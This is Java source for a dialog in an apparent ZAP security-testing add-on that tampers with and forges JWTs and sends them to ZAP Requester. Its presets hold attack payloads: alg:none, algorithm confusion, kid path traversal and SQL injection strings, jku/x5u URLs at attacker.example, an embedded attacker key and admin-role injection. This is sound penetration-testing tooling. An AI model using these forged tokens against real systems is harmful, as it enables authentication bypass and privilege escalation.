/*
 * Crimson JWT - JWT Analyser for ZAP.
 *
 * Renico Koen / Crimson Wall / 2026
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.crimsonwall.crimsonjwt.ui;

import com.crimsonwall.crimsonjwt.analysis.JwtCracker;
import com.crimsonwall.crimsonjwt.jwt.JwtRecord;
import java.awt.BorderLayout;
import java.awt.Dialog;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.GridLayout;
import java.awt.Toolkit;
import java.awt.event.KeyEvent;
import java.awt.Window;
import java.awt.datatransfer.StringSelection;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import javax.swing.BorderFactory;
import javax.swing.JButton;
import javax.swing.JComboBox;
import javax.swing.JComponent;
import javax.swing.JDialog;
import javax.swing.JLabel;
import javax.swing.JOptionPane;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JTextArea;
import javax.swing.JTextField;
import javax.swing.KeyStroke;
import org.json.JSONArray;
import org.json.JSONObject;

/** JWT tampering/forging editor with common attack presets and send-to-Requester support. */
@SuppressWarnings("serial")
public final class JwtTamperDialog extends JDialog {

    private static final long serialVersionUID = 1L;
    private static final String[] PRESETS = {
        "Custom edit",
        "alg:none (strip signature)",
        "RS→HS confusion (HS256)",
        "kid path traversal",
        "kid SQL metacharacters",
        "jku attacker URL",
        "x5u attacker URL",
        "Embedded JWK",
        "Extend exp (+1 year)",
        "Add admin role/scope"
    };

    private final JwtRecord record;
    private final JTextArea headerArea = new JTextArea();
    private final JTextArea payloadArea = new JTextArea();
    private final JTextArea tokenArea = new JTextArea();
    private final JComboBox<String> presetCombo = new JComboBox<>(PRESETS);
    private final JTextField secretField = new JTextField(24);
    private final JLabel statusLabel = new JLabel(" ");
    private String currentToken;

    public JwtTamperDialog(Window owner, JwtRecord record) {
        super(owner, "Crimson JWT — Tamper / Forge Token", Dialog.ModalityType.MODELESS);
        this.record = record;
        setLayout(new BorderLayout(8, 8));
        setSize(820, 700);
        setLocationRelativeTo(owner);

        Font mono = new Font(Font.MONOSPACED, Font.PLAIN, 12);
        headerArea.setFont(mono);
        payloadArea.setFont(mono);
        tokenArea.setFont(mono);
        tokenArea.setEditable(false);
        tokenArea.setLineWrap(true);
        tokenArea.setWrapStyleWord(true);
        headerArea.setText(JsonUtil.toJson(record.getHeaderFields()));
        payloadArea.setText(JsonUtil.toJson(record.getPayloadFields()));
        record.getFindings().stream()
                .filter(f -> f.getType() == com.crimsonwall.crimsonjwt.analysis.FindingType.WEAK_HMAC_SECRET)
                .findFirst()
                .ifPresent(f -> secretField.setText(f.getValueString()));

        JPanel editors = new JPanel(new GridLayout(2, 1, 4, 4));
        editors.add(wrap("Header (JSON)", headerArea));
        editors.add(wrap("Payload (JSON)", payloadArea));
        add(editors, BorderLayout.CENTER);

        JPanel south = new JPanel(new BorderLayout(4, 4));
        JPanel controls = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 2));
        controls.add(new JLabel("Preset:"));
        presetCombo.setToolTipText("Choose a common JWT attack mutation, then click Apply Preset");
        controls.add(presetCombo);
        JButton applyPreset = new JButton("Apply Preset");
        applyPreset.addActionListener(e -> applyPreset());
        controls.add(applyPreset);
        controls.add(new JLabel("HMAC secret:"));
        secretField.setToolTipText("Secret used to sign HS256/HS384/HS512 tokens; prefilled if a weak secret was cracked");
        controls.add(secretField);
        south.add(controls, BorderLayout.NORTH);

        JPanel buttons = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 2));
        JButton buildBtn = new JButton("Build Token");
        buildBtn.setToolTipText("Validate the JSON and rebuild the previewed token");
        buildBtn.addActionListener(e -> rebuildToken());
        JButton copyBtn = new JButton("Copy Token");
        copyBtn.setToolTipText("Copy the forged token to the clipboard");
        copyBtn.addActionListener(
                e -> {
                    rebuildToken();
                    if (currentToken != null) {
                        Toolkit.getDefaultToolkit()
                                .getSystemClipboard()
                                .setContents(new StringSelection(currentToken), null);
                        statusLabel.setText("Token copied to clipboard");
                    }
                });
        JButton sendBtn = new JButton("Send to Requester");
        sendBtn.setToolTipText("Replace the captured token with this forged token and open the request in ZAP Requester");
        sendBtn.addActionListener(e -> sendToRequester());
        JButton resetBtn = new JButton(I18n.t("crimsonjwt.button.reset", "Reset"));
        resetBtn.setToolTipText("Restore the original token header and payload");
        resetBtn.addActionListener(e -> resetToOriginal());
        JButton closeBtn = new JButton(I18n.t("crimsonjwt.button.close", "Close"));
        closeBtn.addActionListener(e -> dispose());
        buttons.add(buildBtn);
        buttons.add(copyBtn);
        buttons.add(sendBtn);
        buttons.add(resetBtn);
        buttons.add(closeBtn);
        buttons.add(statusLabel);
        south.add(buttons, BorderLayout.CENTER);

        JPanel tokenPanel = wrap("Forged token", tokenArea);
        tokenPanel.setPreferredSize(new java.awt.Dimension(780, 110));
        south.add(tokenPanel, BorderLayout.SOUTH);

        add(south, BorderLayout.SOUTH);
        getRootPane().setDefaultButton(buildBtn);
        getRootPane()
                .registerKeyboardAction(
                        e -> dispose(),
                        KeyStroke.getKeyStroke(KeyEvent.VK_ESCAPE, 0),
                        JComponent.WHEN_IN_FOCUSED_WINDOW);
        rebuildToken();
    }

    private void resetToOriginal() {
        headerArea.setText(JsonUtil.toJson(record.getHeaderFields()));
        payloadArea.setText(JsonUtil.toJson(record.getPayloadFields()));
        presetCombo.setSelectedIndex(0);
        secretField.setText("");
        record.getFindings().stream()
                .filter(f -> f.getType() == com.crimsonwall.crimsonjwt.analysis.FindingType.WEAK_HMAC_SECRET)
                .findFirst()
                .ifPresent(f -> secretField.setText(f.getValueString()));
        rebuildToken();
    }

    private JPanel wrap(String title, JTextArea area) {
        JPanel p = new JPanel(new BorderLayout());
        p.setBorder(BorderFactory.createTitledBorder(title));
        p.add(new JScrollPane(area), BorderLayout.CENTER);
        return p;
    }

    private void applyPreset() {
        String preset = (String) presetCombo.getSelectedItem();
        try {
            JSONObject header = new JSONObject(headerArea.getText());
            JSONObject payload = new JSONObject(payloadArea.getText());
            if (preset == null) return;
            switch (preset) {
                case "alg:none (strip signature)" -> header.put("alg", "none");
                case "RS→HS confusion (HS256)" -> header.put("alg", "HS256");
                case "kid path traversal" -> header.put("kid", "../../../dev/null");
                case "kid SQL metacharacters" -> header.put("kid", "' OR '1'='1");
                case "jku attacker URL" -> header.put("jku", "https://attacker.example/jwks.json");
                case "x5u attacker URL" -> header.put("x5u", "https://attacker.example/cert.pem");
                case "Embedded JWK" -> {
                    JSONObject jwk = new JSONObject();
                    jwk.put("kty", "RSA");
                    jwk.put("kid", "attacker");
                    jwk.put("n", "sXchDaQebHnPiGvyDOAT4saGEUetSyo9MKLOoWFsueri23bOdgWp4Dy1WlUzewbgBHod5pcM9H95GQRV3JDXboIRROSBigeC5yjU1hGzHHyXss8UDprecbAYxknTcQkhslANGRUZmdTOQ5qTRsLAt6BTYuyvVRdhS8exSZEy_c4gs_7svlJJQ4H9_NxsiIoLwAEk7-Q3UXERGYw_75IDrGA84-lA_-Ct4eTlXHBIY2EaV7t7LjJaynVJCpkv4LKjTTAumiGUIuQhrNhZLuF_RJLqHpM2kgWFLU7-VTdL1VbC2tejvcI2BlMkEpk1BzBZI0KQB0GaDWFLN-aEAw3vRw");
                    jwk.put("e", "AQAB");
                    header.put("jwk", jwk);
                }
                case "Extend exp (+1 year)" ->
                        payload.put("exp", System.currentTimeMillis() / 1000L + 365L * 24 * 3600);
                case "Add admin role/scope" -> {
                    payload.put("roles", new JSONArray().put("admin").put("user"));
                    payload.put("admin", true);
                    String scope = payload.optString("scope", "");
                    payload.put("scope", scope.isBlank() ? "admin" : scope + " admin");
                }
                default -> {
                    // custom edit
                }
            }
            headerArea.setText(header.toString(2));
            payloadArea.setText(payload.toString(2));
            rebuildToken();
        } catch (Exception e) {
            statusLabel.setText("Invalid JSON: " + e.getMessage());
        }
    }

    private void rebuildToken() {
        try {
            String headerText = headerArea.getText().trim();
            String payloadText = payloadArea.getText().trim();
            // Validate JSON before encoding.
            JSONObject header = new JSONObject(headerText);
            new JSONObject(payloadText);
            String headerPart = b64(headerText);
            String payloadPart = b64(payloadText);
            String alg = header.optString("alg", "");
            String signature = "";
            String secret = secretField.getText();
            String warning = "";
            if (alg.toUpperCase(java.util.Locale.ROOT).startsWith("HS") && !secret.isEmpty()) {
                String signed = JwtCracker.signHs(alg, headerText, payloadText, secret);
                signature = signed.substring(signed.lastIndexOf('.') + 1);
            } else if ("none".equalsIgnoreCase(alg)) {
                signature = "";
            } else if (alg.toUpperCase(java.util.Locale.ROOT).startsWith("HS")) {
                warning = "No HMAC secret supplied — signature left empty";
            } else if (headerText.equals(JsonUtil.toJson(record.getHeaderFields()))
                    && payloadText.equals(JsonUtil.toJson(record.getPayloadFields()))) {
                signature = record.getSignature();
            }
            currentToken = headerPart + "." + payloadPart + "." + signature;
            tokenArea.setText(currentToken);
            tokenArea.setCaretPosition(0);
            statusLabel.setText(warning.isEmpty() ? " " : warning);
        } catch (Exception e) {
            currentToken = null;
            tokenArea.setText("");
            statusLabel.setText("Cannot build token: " + e.getMessage());
        }
    }

    private void sendToRequester() {
        rebuildToken();
        if (currentToken == null) return;
        var message = RequesterSender.buildMessage(record, currentToken);
        if (!RequesterSender.sendToRequester(message)) {
            Toolkit.getDefaultToolkit()
                    .getSystemClipboard()
                    .setContents(new StringSelection(currentToken), null);
            JOptionPane.showMessageDialog(
                    this,
                    "ZAP Requester is not available. The forged token was copied to the clipboard.",
                    "Crimson JWT",
                    JOptionPane.INFORMATION_MESSAGE);
        } else {
            statusLabel.setText("Sent to Requester");
        }
    }

    private static String b64(String text) {
        return Base64.getUrlEncoder()
                .withoutPadding()
                .encodeToString(text.getBytes(StandardCharsets.UTF_8));
    }
}
